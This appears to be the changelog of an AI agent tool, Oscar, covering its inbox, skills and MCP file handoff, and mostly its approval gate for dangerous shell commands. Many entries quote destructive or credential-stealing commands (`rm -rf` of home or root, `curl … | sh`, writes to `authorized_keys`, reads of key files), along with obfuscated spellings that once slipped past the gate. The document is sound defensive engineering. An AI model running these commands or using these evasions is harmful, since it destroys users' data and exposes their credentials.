  stored). `oscar inbox` lists them (`●` unread), `show` reads one, `read`,
  `unread` and `remove` sort them, and `oscar inbox reply <n> ["text"]`
  opens the run's own conversation in the chat, so a reply starts from
  everything the run did. The full-screen chat counts unread results on
  its status line (`✉ 2 unread · /inbox`), announces one filed while it is
  open, and `/inbox` lists them to open one right there; the line chat has
  `/inbox` too. The dashboard has an Inbox page with an unread badge, a
  browser notification for each new result once turned on, and its Chat
  page continues a result's conversation. An unread result is kept past
  the last 50 runs a job keeps (up to 200 more). Chat gateways have no
  inbox: jobs deliver to chats there.

### Changed
- `deliver: origin` (and leaving `deliver` empty) on a job made in a
  terminal means the inbox; `none` still stores results only. Jobs made
  before keep delivering where they did (`oscar cron edit <job> --deliver
  inbox` sends one to the inbox). The dashboard takes several places to
  deliver to, as the command line does.

## [0.1.44] - 2026-12-04

### Added
- OpenCode Go takes `reasoning_effort` (and `/reasoning`, `--reasoning`,
  a model's own `[models."opencode-go:<model>"]` level). Until now Oscar
  sent Go no reasoning setting at all, and every model thought at its
  provider's default. Each model gets the levels Go's own model list gives
  it, the nearest one when a level is not among them (GLM-5.3 has low,
  high and max, so `medium` goes as `high`): `reasoning_effort` for the
  chat models (GLM, Kimi, DeepSeek, Hunyuan), `output_config.effort` for
  MiniMax M4 and Qwen 3.8 (`none` turns Qwen's thinking off), and the
  `gpt-`/`grok-` models' own levels. MiniMax M3 thinks only when asked:
  any level turns its thinking on, `none` off. Models Go lists no levels
  for (MiMo, Step) are sent nothing, as before; `oscar doctor` and `oscar
  config set reasoning_effort` say how the level goes to the configured
  model.

### Fixed
- The full-screen chat draws each `[approve:auto] …` line right above the
  card of the call it allowed. The line went to the screen on a channel
  of its own, beside the turn's events, and was drawn above or below the
  card at random; it now goes with the turn's events, in the order things
  happened (the dashboard and `--line` mode already kept that order).

## [0.1.43] - 2026-12-03

### Added
- Skills turn off by category, all bundled ones at once, and on one
  surface: `oscar skills disable | enable <names or categories…>
  [--bundled] [--on <surface>]`, `oscar skills toggle [--categories] [--on
  <surface>]` (tick them in a list on the terminal: type to narrow, Space
  switches, Enter saves) and `oscar skills categories`. A bundled skill's
  category is its folder in the repository (`productivity`, `research`, …);
  any skill can set its own with `category:` in its frontmatter.
- `skills_disabled_<surface>` in config.toml (`cli`, `tui`, `matrix`,
  `telegram`, `discord`, `slack`, `api`, `acp`, `cron`), on top of
  `skills_disabled`: a skill turned off there is left out of that surface's
  skill index and `/` menu, and refused when loaded there, the refusal
  naming the setting. `oscar skills list` says where a skill is off,
  `oscar skills index --on <surface>` shows the index as a surface sees it,
  and `oscar prompt-size --surface` counts it so.

### Changed
- `oscar-agent`, Oscar's skill about itself, can no longer be turned off:
  the lists pass over it and the dashboard refuses.
- The chat platforms' `/` menus and the terminal chats' skill commands no
  longer offer a skill that is turned off, where they offered it and
  refused it when used.

## [0.1.42] - 2026-12-03

### Fixed
- An MCP server's own log lines no longer land on the full-screen chat.
  Oscar started a local (stdio) server with its stderr on the terminal, so
  whatever the server logged (a JSON line per tool call, for one) was
  drawn over the screen and stayed there, on the input box, until something
  else was drawn over those cells. A server's stderr now goes to Oscar's
  log, one line at a time under the server's name: `~/.oscar/logs/tui.log`
  while the chat screen runs, the gateway's log for the gateway, stderr for
  a plain command, as before. A server that fails to start says why in the
  error (`… (its stderr ended: error: BILLING_API_SECRET is not set)`), where
  that went to the terminal.

## [0.1.41] - 2026-12-03

### Fixed
- "Allow for this session" on a dangerous command over `ssh` is for the
  server in three more cases, where it was only the kind of danger and the
  next dangerous command there asked again: a command run in another
  folder (models that pass `workdir`, shown as `cd /srv/app && ssh host
  '…'`), a command for the other side in double quotes with a backslash in
  it (`ssh host "find /srv -printf '%m %p\n' | head"`), and a line of ssh
  commands to that one server joined by `&&`, `||` or `;` (`ssh host 'rm
  -rf /srv/old' && ssh host 'test ! -e /srv/old'`). A backslash in double
  quotes only quotes; `$`, backticks and `$( )` there are worked out on
  this machine and still keep the grant to the kind of danger, as do
  another server or a command run here in the same line, a pipe between
  them, and an ssh configuration file named from another folder (`-F
  ./ssh_config`).

## [0.1.40] - 2026-12-03

### Fixed
- The full-screen chat's approval box blanks the rows it covers across the
  whole width, and so do its other pop-ups (questions, the secret prompt,
  the pickers, the transcript browser): cut-off words of the chat behind
  them ("yo" of `you ›`) no longer show beside the box.
- A dangerous command's prompt says its dangers alone: a line that changes
  into a folder, deletes one and makes another reads "dangerous: recursive
  delete — a human must approve", where it listed "unrecognised program
  'cd'; recursive delete; mkdir can modify state; tar can modify state; …".
  `ssh`, `sudo`, `sh -c` and the like say the dangers of what they run the
  same way ("ssh runs a dangerous command on the other side: recursive
  delete"). What "allow for this session" covers and what the audit log
  records are unchanged.

## [0.1.39] - 2026-12-02

### Changed
- "Allow for this session" on a dangerous shell command covers each kind
  of danger in it, wherever it works, the way upstream does: after
  `rm -rf build`, "recursive delete" covers `rm -rf /var/lib/app`, `sudo rm
  -rf …` and `ssh host 'rm -rf …'`; after `kubectl delete pod web-1`,
  "delete removes resources from the cluster" covers the other kubectl
  deletes; the same for `docker rm`, force pushes, `DROP TABLE`, reading a
  kind of secret store and the rest. A command is covered when every danger
  in it is of a kind allowed (the 🔁 choice lists them all, also one the
  prompt's reason does not name: "find deletes files; recursive delete"),
  until the time is up (`dangerous_session_minutes`, an hour by default).
  It covered one danger in one folder for one plain command, and anything
  else only as that exact command, so a task asked about every new command.
  Still the exact command: a command not read to the end, and a read or
  write of a secret store in a command that names more than one place.
  `ssh` to one server keeps its grant for the server. What is refused stays
  refused. A dangerous prompt no longer ends in "every time": the choice
  says what it covers.

## [0.1.38] - 2026-12-02

### Changed
- A memory or skill card in the full-screen chat says what changes:
  `🧠 memory  add user: Deploys the site with rsync…`, `📚 skill_manage
  create deploy-site`, where it repeated the tool's name. A resumed
  conversation shows the same cards.
- An auto-approval note (`[approve:auto] …`) shows at most 80 characters
  of the call, like a card, in the full-screen chat and on the dashboard's
  chat page, where it showed all of it over several lines; a skill's
  whole text or a long script stays in the audit log and on its card.

### Fixed
- "Allow for this session" on a dangerous command over ssh covered only
  that exact command, so work on a server asked about every new command
  (a Craft CMS setup on one server: 11 prompts in 17 minutes). It now
  covers dangerous commands over ssh to that server for the session's
  time (`dangerous_session_minutes`, an hour by default): "dangerous
  commands over ssh to root@203.0.113.7", the login, port, jump host and
  configuration file part of the server. Only where every danger is the
  command's, on the other side: the same `ssh` with a harmless command is
  not dangerous (no `ProxyCommand`, no log file written here, no options
  after the server), and nothing here works out a word of it (no `$` or
  backticks outside single quotes, no second command, pipe or redirect but
  its own output merged or dropped, `2>&1`, `>/dev/null`). Anything else
  stays the exact command; what is refused stays refused.
- A variable set from a substitution of several words (`PW=$(grep KEY
  creds | cut -d= -f2)`, `ADMINPW=$(openssl rand -hex 16)`) was read as
  a command named by the substitution's second word: "unrecognised
  program 'KEY'", 'rand'. It is one assignment now; the command after it
  is judged as before, never more mildly than reading the words one by
  one (a verdict over 18,766 test commands did not change).
- Reading memory (`memory` with `list`) was shown as a change, in the
  learning colour with 🧠; only changes are now.

## [0.1.37] - 2026-12-01

### Changed
- In the full-screen chat, what Oscar learns stands out: a change to his
  memory (🧠) or his skills (📚) is shown in the theme's green, not muted
  like the other tool calls, and so are the learning loop's notes after a
  turn (a memory or skill saved, or waiting for your yes). A change that
  failed looks like any failed call.

### Fixed
- The full-screen chat's `context` share stood still for the whole of a
  turn: it was worked out when the turn started and when it ended, so an
  agent busy for half an hour showed the 1% it began with. It now follows
  every model call, from the prompt size the provider reports (cached
  input included).
- A blank row keeps the conversation off the input box, and off the pet
  above it, where the last line of text sat right on them. A screen
  shorter than 16 rows keeps every row for the conversation.

## [0.1.36] - 2026-12-01

### Added
- The full-screen chat shows the conversation's task list: the dock gives
  the progress and the items around the one under way while something is
  left to do (one line when folded), the status line has a `tasks` field
  (`☰ 4/9`), and `/todo` prints the whole list. See
  [the task list](docs/chat-and-tui.md#the-task-list).
- A pixel pet (`pet = "on"`, `/pet`): a small sprite above the input box,
  in the theme's colours, that shows what Oscar is doing — idle, thinking,
  running a tool, waiting for you, done, an error, asleep. `pet = "still"`
  shows the states without animating. Off by default. See
  [the pet](docs/chat-and-tui.md#the-pet).
- Pets to choose from and pets of your own: a dozen come with Oscar, `/pet`
  opens a picker that shows the highlighted one in every state, and
  `$OSCAR_HOME/pets/<name>.toml` adds yours (letters as pixels, theme
  colours or your own, up to 16×8). `/pet new <description>` has the chat's
  model draw one, previewed before you save it; `/pet again <changes>`
  revises it, `/pet edit` and `/pet reload` work on the files.
- Web addresses in the full-screen transcript are clickable (OSC 8
  hyperlinks), a wrapped one as one link; `hyperlinks = "off"` keeps them
  plain. See [clickable links](docs/chat-and-tui.md#clickable-links).

## [0.1.35] - 2026-12-01

### Fixed
- Two kinds of ordinary commands were taken for dangerous ones and asked
  for every time, so "allow for this session" did not help: each new
  command was a new question.
  - An interpreter's own code was also read as a shell line. A PHP or
    Perl array's `=>` became a redirect, so `php -r '$p =
    ["dir"=>"/var/www/x"];'` (also over `ssh`) was refused as a write to
    `/var`. The code is judged as code, as before: `php -r
    'system("rm -rf ~")'` and a key file read in the code still ask a
    person every time, and words after the code are still read.
  - A regular expression in quoted text was taken for a path when it
    only started with a pattern: `.*/\1/` of `sed "s/.*=
    *'\([^']*\)'.*/\1/"` became a folder `~/.*` with a file in it, "an
    SSH private key". A piece that starts with a pattern and not at a home
    or a variable is no path.
  Nothing to do.

## [0.1.34] - 2026-12-01

### Added
- A scheduled job can set priority processing for its own runs: `oscar
  cron add … --fast off` (or `on`, or `inherit`), `oscar cron edit <job>
  --fast off`, `--clear fast`, and `fast` for the `cronjob` tool. `off`
  keeps the job's runs at normal speed and price whatever `fast_mode`
  says; `on` asks for priority processing where the provider offers it;
  unset, the job follows `fast_mode`. `oscar cron show` says which. The
  session store's schema goes to version 11 for it (one new nullable
  column, added when Oscar first opens the store; an older Oscar keeps
  reading it) ([docs/scheduling.md](docs/scheduling.md#what-a-job-runs-with)).
- A local file can be handed to an MCP tool. Tools that edit an image or
  read a document take the file as base64 or as a `data:` URL, and Oscar
  had no way to give them one: the model ran `base64` on the file, read
  the output back into the conversation and then had to write it out
  again as the tool's argument, tens of thousands of tokens for a 22 KB
  picture, so the request stalled until it timed out, was retried with
  the same bloated conversation, and the turn ended in a network error.
  Now a string argument may name the file, and Oscar puts the content in
  when it sends the call: `oscar-file+base64:<path>` becomes the file in
  base64, `oscar-file+data:<path>` becomes `data:<type>;base64,…` with the
  type read from the file's first bytes (else from its name). The
  reference must be the whole value (anywhere in the arguments, in a list
  or a nested object); the same words inside a longer text are sent as
  written. The path is absolute, relative to the workspace or from `~/`
  (not with `sandbox = "ssh"`: the file is the remote machine's, and `~`
  is not expanded there). It works for every MCP server, local and
  remote, for `mcp_call`, and for a prompt's arguments
  ([docs/connectors.md](docs/connectors.md#mcp-servers)).
  - **It reads what `read_file` reads and nothing more.** The file is
    found and judged by the file tools' own code: the workspace only in
    the `workspace` and `docker` sandboxes, the remote machine's files
    with `sandbox = "ssh"`, never Oscar's own folder. SSH keys, cloud
    credentials, other agents' key files, `.env` files and
    `protected_paths` are refused with the words `read_file` uses, and
    no approval mode changes that. On this machine a link is judged as
    the file it leads to; over ssh a path is judged as it is written, as
    for `read_file` there. The MCP call still asks as before, and the
    question shows the reference, so you see which file would leave the
    machine.
  - Only a regular file, up to 20 MiB (40 MiB for one call). A file that
    is missing, a folder, too large or refused stops the whole call: the
    tool answers with the reason and nothing is sent to the server.
  - **A file that holds a key or token is not sent.** `read_file` shows
    the model such text masked, or does not show the file; as an
    argument it would go as it is. Every file is searched for the token
    shapes and the secrets Oscar masks, whatever the file looks like:
    text with colour codes or bytes that are no UTF-8, UTF-16, text
    behind a picture's or a PDF's first bytes, the arguments of a
    running program (`/proc/<pid>/cmdline`), and the text of a PDF or an
    office document, where it is compressed. Not found: a key inside an
    archive or in a document whose text cannot be read.
  - The conversation keeps the reference. The call as stored in the
    session, written to the approvals audit log, shown in the chat and
    sent back to the model is the short string the model wrote; the
    file's content is only in the message to the server.
  - A server that sends the file back does not put it into the
    conversation either. A stretch of an answer that is 64 or more
    base64 characters of a file the call carried becomes a note naming
    the reference, also when the server wraps it in lines, writes `/` as
    `\/`, uses the URL-safe alphabet, percent-encodes it, cuts it short
    or starts in the middle. So the model, the session and the large
    outputs Oscar saves do not get megabytes of a file they have by
    name. What the tool made itself stays whole: a new image in base64 is
    not touched, also when a part of it is the same as in the file sent.
  - Each file that goes is in the log (`oscar logs agent`): the server,
    the tool, the reference, the real path, the size and the SHA-256,
    never the content.
  - The model is told in one short paragraph of the system prompt, only
    while MCP tools are offered to it (`oscar prompt-size` counts it, and
    the tool-search note, as "notes on the offered tools").
  - A file for an **untrusted** server always asks a person, in every
    approval mode, also when the tool says it only reads and for a
    prompt's arguments: the file would leave the machine for a server you
    did not vouch for.

### Changed
- Every dangerous command can be allowed for the session, and the grant
  ends after a time. With `approve = "auto"` the only prompts a chat sees
  are the dangerous ones, and most of them had two answers, allow and
  deny: reading another agent's keys, `sudo`, a command on another
  machine, deleting a cluster resource or a bucket were asked again every
  time a task repeated them, and the few that had a session answer got it
  for one exact command. Now every dangerous prompt has three answers on
  every surface (✅ allow once, 🔁 allow for this session, ❌ deny;
  `!approve session`; the buttons on Telegram, Discord and Slack; `s` in
  the terminal chats; the dashboard; `"scope": "session"` over the API; an
  option in editors over ACP), and the session answer says what it covers
  and for how long: "🔁 allow for this session (60 min): reading another
  agent's keys".
  - **What it covers.** For one plain command that works on files of
    this machine, with every path of it in the folder it runs in (`rm
    -rf`, `find -delete`, `chmod -R`, `chown -R`, `truncate`, `dd of=`,
    `rsync --delete` between two folders, git's `reset --hard`, `clean`
    and `checkout .` in a checkout): that danger in that folder
    ("recursive delete in /srv/app" covers `rm -rf dist` and `rm -rf
    build/*` after `rm -rf build`, not `git clean`, not `rm -rf
    /var/lib/app`). A path is in the folder as the shell reads it, quotes
    off, with no `..`, and with the links on the way followed; a link
    named like an option (`-o`) and, for a command that changes a file
    where it is, a hard link are not. The paths are checked just before
    the command runs, not while it runs. For one
    plain command that reads a secret store, names that one place and
    only reads: that kind of store (another agent's keys, not `~/.ssh`).
    For a tool of an untrusted MCP server: that tool.
  - **For anything else only an identical repeat is covered**: the
    prompt then says "this exact command in <folder>". That is whatever
    reaches another machine or system (`ssh`, `docker`, `kubectl`,
    `helm`, `terraform`, the cloud and database tools, `git push
    --force`, `git branch -D`, `sudo`), a line of several commands or a
    pipe, anything the shell works out (`rm -rf "$DIR"`, `eval "$x"`,
    `curl … | sh`), a path outside the folder or through a link that
    leaves it, a program named by its path, a command that does more with
    a secret store than read it, and Oscar's own command line. One
    character more asks again.
  - **It ends.** A grant for a dangerous call lasts 60 minutes, or until
    the conversation ends if that comes first. `dangerous_session_minutes`
    (`OSCAR_DANGEROUS_SESSION_MINUTES`) changes it and 0 means until the
    session ends. `oscar doctor` shows it. The time is the wall clock's:
    it runs on while the machine sleeps. "Allow for this session" for a
    call that is not dangerous lasts until the session ends, as before.
  - **You are told when it is used.** A dangerous call that runs under
    your grant leaves a line in the chat or the terminal ("🔁 bash:
    allowed by your session approval, 42 min left"), besides the
    `session_approved` line in the audit log (now with `minutes_left`)
    and the `approval_decided` hook.
  - **What did not change.** A command the check refuses stays refused:
    it is not asked about, so there is nothing to allow. Where nobody can
    answer (`oscar run` without a terminal, scheduled jobs, the API
    without a key) a dangerous call is still refused. A grant is for one
    conversation and the folder it was given in, is kept in memory only,
    and does not count while approvals are `never`. "Allow always" is
    still never offered for a dangerous call. A payment card
    (`fill_card`) and a local file handed to an untrusted MCP server
    still ask every time.
  - The reason in a prompt no longer ends in ", every time". In the API
    `approval.request` has `offer_session: true` for a dangerous call
    too, with two new fields, `session_scope` and `session_minutes`.
    Editors get the session option for a dangerous call as an option of
    the kind `allow_once`, named with what it covers, so an editor does
    not keep it on its side
    ([docs/approvals-and-sandbox.md](docs/approvals-and-sandbox.md#answers)).
- A redirect or a copy into a key file is judged like `tee` into it. `tee
  ~/.oscar/credentials.env` was refused, and `echo KEY=… >>
  ~/.oscar/credentials.env`, `printf … > "$OSCAR_HOME/credentials.env"`,
  `cp new.env ~/.oscar/credentials.env` and `mv` there asked like any
  write, which `approve = "auto"` runs: a line the model was talked into
  could replace Oscar's keys or point them at another server. Now a
  redirect (`>`, `>>`, `>|`, `2>`, `&>`, `>&file`), `cp`, `mv`, `install`,
  `ln`, `rsync`, `scp` and `dd of=` that write one of Oscar's own key
  files (`credentials.env` and every other `*.env`, `auth/`,
  `mcp/tokens/`, `vault/`, `dashboard.token`) are refused in every
  approval mode, and one that writes another program's credential file
  (`~/.npmrc`, `~/.pypirc`, `~/.git-credentials`, `~/.pgpass`,
  `~/.docker/config.json`, `~/.config/gh/hosts.yml`, another agent's
  `.env` or `auth.json`) asks a person every time, as `tee` there did.
  The file is found as for reading: `~`, `$HOME`, `$OSCAR_HOME`,
  `"${OSCAR_HOME:-$HOME/.oscar}"/…`, a variable of the command, inside `sh
  -c`, by its name alone after `cd` into the folder or with `workdir`
  there, and copied into the folder under its name (`cp credentials.env
  ~/.oscar/`). A name alone is written where the line stands when the
  command runs (`cd ~/.oscar && cd ~/project && echo … > credentials.env`
  writes the project's file). Unchanged: a redirect or a copy into the
  workspace, `/tmp` or your home asks like any write; `> /dev/null` and
  `2>&1` write nothing; a `.env` file you make somewhere asks like any
  file; and
  Oscar's settings (`config.toml`), `mcp.json`, skills and memory ask by
  a redirect as they do by `tee` or `cp`. **If a command of yours appends
  a token to `~/.npmrc` or another of those files under `approve =
  "auto"`, it now waits for a person, and is refused where nobody can
  answer (a scheduled job): write the file yourself, or run that step
  from your own terminal. Oscar's own keys are set with `oscar setup`**
  ([docs/approvals-and-sandbox.md](docs/approvals-and-sandbox.md#writing-a-secret-store)).
- The other ways of writing a key file are judged like `tee` into it as
  well: none is milder than `tee` there. `tee ~/.ssh/authorized_keys` was
  refused, and `curl -o ~/.ssh/authorized_keys https://…`, `wget -O`,
  `sort -o` and `sponge` there asked like any command, which `approve =
  "auto"` runs. So did `touch`, `chmod` and `chown` of Oscar's keys, `tar
  -xf … -C ~/.oscar`, `unzip -d`, `git clone … ~/.ssh`, `wget -P ~/.ssh
  https://…/authorized_keys`, `cd ~/.ssh && curl -O …`, `rm
  ../.oscar/credentials.env` (a path that is not written from its start)
  and `f=~/.ssh/authorized_keys; echo … >> "$f"`. Each is now what `tee`
  into the same file is: refused for Oscar's own keys and for the
  credential files (`~/.ssh`, `~/.aws`, `~/.kube/config`, `~/.netrc`,
  Claude Code's settings), and a person is asked every time for another
  program's credential file. A download is judged by the name it is
  saved under (the last name of its URL, in `-P`, `--output-dir` or the
  folder the line stands in). An archive unpacked or a repository cloned
  into a folder is judged by the folder: one kept for credentials,
  Oscar's home and its key folders are refused, and a folder another
  program keeps its credential file in (`~/.docker`, `~/.config/gh`) asks
  a person every time. A glob that may match a credential file is one
  (`> ~/.netr?`). Unchanged: the same programs on ordinary files (`curl
  -o out.json`, `sort -o sorted.txt`, `touch notes.md`, `chmod +x
  script.sh`, `tar -xf a.tar -C build`, `git clone` into a project). An
  archive unpacked or a repository cloned into your home folder itself
  asks a person every time where the command says that is the place
  (`tar -xf … -C ~`, `unzip -d ~`, `git clone … ~`, `cd ~ && tar -xf
  …`): it may hold a `.npmrc` or a `.netrc`. One unpacked where the
  command starts is asked about like any command, also where the
  workspace is your home folder (`tar -xzf a.tgz`, `unzip a.zip`, `curl …
  | tar xz` with no folder named). Every `-C` of a `tar` counts (`tar
  -xzf a.tgz -C build -C ~/.ssh` is refused). `7z x -o<folder>`, `cpio -i
  -D`, `git archive -o` and `git worktree add` are judged the same way.
  A command started in a folder (`workdir`) writes there as behind `cd
  folder &&`: `tee config` started in `~/.kube` was asked of a person and
  is refused, as `cd ~/.kube && tee config` is. And a line is followed
  from the workspace, where Oscar knows it: from a project in your home
  folder, `cd ../../.. && cd home/<you>/.ssh && echo … >>
  authorized_keys`, `cd "$PWD/../.ssh" && …`, `cd "$(dirname
  "$PWD")/.ssh" && …` and `cd ~+/../.ssh && …` were asked of a person
  and are refused, and `cd .. && rm .npmrc` is refused as `rm ~/.npmrc`
  is. Not followed: what a program writes from its
  own code (`python3 -c "open(…, 'w')"`, `perl -e`, `node -e`), which is
  judged as a read of the files it names, and the programs that are not
  among those above (`git init <folder>`, `git config --file`, `openssl
  … -out`, `gpg -o`, `zstd -o`, `patch`, `ed`, `vim -c`), which are
  judged as in 0.1.33. **If a command of yours runs
  `chmod 600 ~/.npmrc` or downloads into one of those files under
  `approve = "auto"`, it now waits for a person, and is refused where
  nobody can answer**
  ([docs/approvals-and-sandbox.md](docs/approvals-and-sandbox.md#writing-a-secret-store)).
- `send_file` (and `MEDIA:` lines and files named in a reply) looks for
  keys and tokens in every file, not only in clean text. A key was found
  in a file that is nothing but readable text; colour codes, one byte
  that is no UTF-8, a form feed, a NUL, UTF-16, or a picture's or PDF's
  first bytes in front of the text let the same key through. Now the
  bytes are searched whatever they look like, and the text of a PDF or
  an office document as well. Pictures, audio, video and archives go as
  before. Nothing to do.
- A secret mcp.json takes from the environment or `credentials.env`
  (`${GITHUB_TOKEN}`, `${MCP_TICKETS_API_KEY}`: a variable that is a
  token, key, password or secret by its name, eight characters or more)
  is masked from then on wherever Oscar masks keys: in tool results, in
  logs, and in the checks above. It ends up in a server's arguments,
  environment or headers, and a token with no recognisable shape used to
  be shown like any other text when something printed it.
- `eval` of what a tool prints for its shell (`eval "$(pyenv init -)"`,
  `eval "$(ssh-agent -s)"` and the other forms listed in
  [docs/approvals-and-sandbox.md](docs/approvals-and-sandbox.md#policy-tiers-for-shell-commands))
  no longer asks a person because the line also sets `PATH` or defines
  some function or alias. 0.1.33 asked for either, so pyenv's own setup
  line (`export PATH="$HOME/.pyenv/bin:$PATH"; eval "$(pyenv init -)"`)
  and `eval "$(pyenv init -)"; python3 -c 'print()'` needed an answer
  every time, under `approve = "auto"` too. Setting `PATH` no longer
  counts: a program found through a changed `PATH` could do the harm
  itself when it runs, and running a program is judged as that. A
  function or an alias counts only when it gives the tool's own name
  another meaning (`pyenv() { …; }`, `function ssh-agent { …; }`, `alias
  pyenv=…`), or the name `eval`, `command` or `builtin`; `hash -p` and
  `enable -f` count for that name too. They are read from the command's
  words, so `print()` in the code of `python3 -c` is no function. The rest
  is as in 0.1.33: only the listed forms, written out and whole (`eval
  $(ssh-agent -s; curl …)` asks). The same counts for a function named
  `command_not_found_handle` (zsh: `command_not_found_handler`), which is
  what the shell runs for a tool it does not find, and for the text of a
  function kept in a variable (`a='pyenv() { …; }'; eval "$a"`). A name
  the shell works out when the line runs may be any name, so it counts
  for every tool: `a=pyenv; eval "$a() { …; }"`, `hash -p /bin/cat $a`,
  `alias {pyenv,x}=cat`, `env "$n=() { …; }" bash -c '…'`. So does an
  `eval` beside the form of what is not in the line (`eval "$x"; eval
  "$(pyenv init -)"`): that one is new, 0.1.33 let `x=1; eval "echo $x";
  eval "$(pyenv init -)"` through. Three more spellings 0.1.33 let
  through ask now: `\alias pyenv=…`, `al""ias pyenv=…` and
  `BASH_ALIASES[pyenv]=…` in front of the form.
- A recursive delete of all there is in the folder a line has moved to is
  judged like the same delete with the path written out. `cd ~ && rm -rf
  *` asked a person, as a recursive delete, where `rm -rf ~/*` was
  refused. It is refused now, in every approval mode, and so are `cd &&
  rm -rf *`, `cd "$HOME"; rm -rf ./*`, `pushd ~ && rm -rf *`, `cd ~ &&
  find . -delete`, `cd / && rm -rf *`, `cd /etc && rm -rf *` and `cd
  /home && rm -rf bob`, also behind `sudo` and inside `sh -c '…'`. (`cd
  "$HOME"; rm -rf ./* .*` was refused before, for the key files `.*`
  takes.) The `cd` counts for the shell it moves and for no other: not
  one inside `( … )` or `$( … )` that has closed, in a command of a
  pipeline (`cd ~ | …`, `… | cd ~`), in the background (`cd ~ &`), in
  the lines of a here-document (those run wherever they are fed to: `ssh
  host <<EOF`, `docker exec -i app sh <<EOF`), or in an `if`, a loop or
  an arm of a `case` that has ended; not `pushd -n`; and not a folder the
  shell works out (`cd "$dir"`, `cd -`, `cd ~-`). A function of the line
  that deletes is judged where the line calls it: `clean() { rm -rf *; };
  cd ~; clean` is refused, the same function called in `/tmp/x` is not.
  Everything else is what it was: `cd ~ && rm -rf projects/old`, `cd
  ~/project && rm -rf build`, `cd /tmp/x && rm -rf *`, `rm -rf *` with no
  `cd`, and `rm -rf ../*` ask a person. The reason says which folder
  (`find deletes all there is in /, the filesystem root: the command runs
  after cd /`). **A command that empties a home folder this way is no
  longer offered for approval: run it yourself if you mean it.**
- Claude Code as the model (`claude-code`): a conversation's private
  files are kept in Oscar's home, not among the temporary files. The
  system prompt, the MCP settings and (for the seconds until Claude Code
  has read them) the sign-in settings lay in
  `/tmp/oscar-claude-code-<pid>-<random>`, where a search of all of
  `/tmp` (`grep -r … /tmp`) read the sign-in settings without a question
  in those seconds. They are now in
  `$OSCAR_HOME/run/claude-code/<pid>-<random>` (mode 0700, the files
  0600). Every file in `run/claude-code/` is Oscar's own to the approval
  gate, like its keys: a tool call that reads, writes or deletes one is
  refused, by the shell and by the file tools, in every approval mode
  (listing names there reads no file and is judged as anywhere else).
  `run` and `run/claude-code` are used only as folders of your own that
  nobody else can enter: each is looked at before anything is made in it
  (`run` first) and made by itself where it is missing; one that is open
  to others is closed (mode 0700); with a symbolic link or a file in
  their place, or a folder of another user's, the conversation does not
  start and says where and why, and nothing is made or written there.
  Claude Code still runs in a private folder among the temporary files,
  which now holds nothing but the socket to Oscar's tools and an empty
  lock file. Folders that an Oscar that was killed left behind are
  removed when Oscar next starts and when a conversation starts, in both
  places: at start, a folder whose lock nobody holds, however lately it
  was in use. Those of 0.1.33 in the temporary files, which have no
  lock, go when their process is gone; their `sign-in.json` stays
  guarded as before. A folder whose lock cannot be read is left alone,
  and so is one without a lock on a system that lists no processes (no
  `/proc`).
  `oscar backup` and `oscar profile clone` leave `run/` out.
  Nothing to do.

### Fixed
- 📄 ("shows it first") on a memory notice showed every memory change
  waiting for approval, not the one the notice was about, so one tap could
  post days of waiting changes into the chat at once. It shows that
  notice's change now, with the commands to approve or reject exactly it,
  and says in one line how many other changes wait and since when
  (`memory pending` still lists them all). Nothing to do.
- Oscar's home is guarded when `--home` names it. The approval gate knew
  the home from the `OSCAR_HOME` variable only, so with `oscar --home
  /srv/oscar2` and no variable a tool call read
  `/srv/oscar2/credentials.env`, `auth/` and `vault/` there without a
  question: only `~/.oscar` and its profiles were refused. Every tool
  call is now judged with the home Oscar runs with (`--home`,
  `--profile`, `OSCAR_HOME`, else `~/.oscar`), and `$OSCAR_HOME` in a
  command is that home where a key file is deleted (`rm
  $OSCAR_HOME/credentials.env` asked, and is refused) as it was where
  one is read. Nothing to do.
- A path written with a word in place of a variable is judged as both.
  `cat "${OSCAR_HOME:-$HOME/.oscar}"/auth/x.json` and `cat
  "${XDG_CONFIG_HOME:-$HOME/.config}/gh/hosts.yml"` ran without a
  question, and `rm -rf "${HOME:?}"` asked as a recursive delete, where
  the same paths written out were refused or asked a person as a read of
  a key file. `${NAME:-word}`, `${NAME-word}`, `${NAME:=word}`,
  `${NAME:+word}` and `${NAME:?word}` are now read with the word and
  with the variable, for reads, writes, deletes and redirects. An
  ordinary word there is an ordinary path: `cat "${DIR:-.}/README.md"`
  and `rm -rf "${BUILD_DIR:-build}"` are what they were.
- A long or deeply nested command no longer keeps the approval gate busy
  for seconds, minutes or without end: judging takes a time that grows
  with the length of the command, and no command of a megabyte or less
  takes two seconds (1.5 s for the slowest one known). Before, 1.5 kB of
  `$((1<<` repeated
  did not come back within a minute, `cd /w; cd a1; … cd a18; ls x` (130
  bytes) took half a minute and twenty such `cd`s more than two minutes, and
  4000 lines of `cd /tmp/dN && ls` took 90 seconds, a hundred kilobytes
  of `cd a; echo $(cd a; cd a && ` half a minute, and `case x in a)
  <({1..9}` repeated four times as long for twice the length (seven
  seconds for 25 kB). Four kinds of
  command are now not read to their end and ask a person every time,
  with the reason saying which: one nested deeper or in more ways than
  is read (as before, now also where only the search for key files went
  that deep); one that may stand in more than 1024 folders ("the command
  changes folder more often than this policy follows": more than a
  thousand different folders, or a row of some ten `cd`s that may each
  have failed, into folders whose names the shell works out, `cd a*; cd
  b*; …`); one over 8 MiB ("too long to judge"), which no shell here
  is started with; and, under all of these, one that takes more work to
  judge than a command may ("the command takes more work to read than
  this policy does: too much to judge, so a person decides"). That work
  is counted in steps (characters read and copied, commands, paths
  looked up) and never timed, so the same command is judged the same on
  every machine: sixteen million steps, and six more for each byte of
  the command, of which the costliest of 150,000 recorded commands took
  about a fifth. A command that names one of Oscar's own key files is refused
  all the same, wherever in such a command the name stands (before, `cat
  ~/.oscar/credentials.env; echo $((1<<$((1<<…` was only asked about),
  and so is what its words spell out as they stand (`rm -rf /; …`).
  In a command that is not read to its end the name is looked for with
  no trust in how it is written: with every quote and backslash taken
  out (`~/.osc''ar`, `"$HOME"/.oscar`, `~/$'.oscar'`), the name of
  Oscar's home anywhere as a name of a path (`cd; cd .oscar; cat
  credentials.env`, `cat ~/.oscar/cred$(:)entials.env`), with what the
  line sets its variables to in their place (`a=.os; b=car; cd ~; cd
  $a$b; cat credentials.env`), and a pattern or a list in braces that
  may come to a path under it (`~/.osc*`, `~/.{oscar,x}`). A variable
  the line does not set says nothing: a long script that ends in `cat
  $ROOT/README.md` or `echo ok > "$LOGDIR/ok"` is asked of a person like
  any command that is not read to its end, and is not refused. `tar` with many `-C` took twice as
  long for each one more (ten seconds at twenty), and `while cd "$d" &`
  repeated the square of its length (eighteen seconds for a hundred
  kilobytes): both are judged in hundredths of a second.
- A line that goes through the folders of a project is followed from
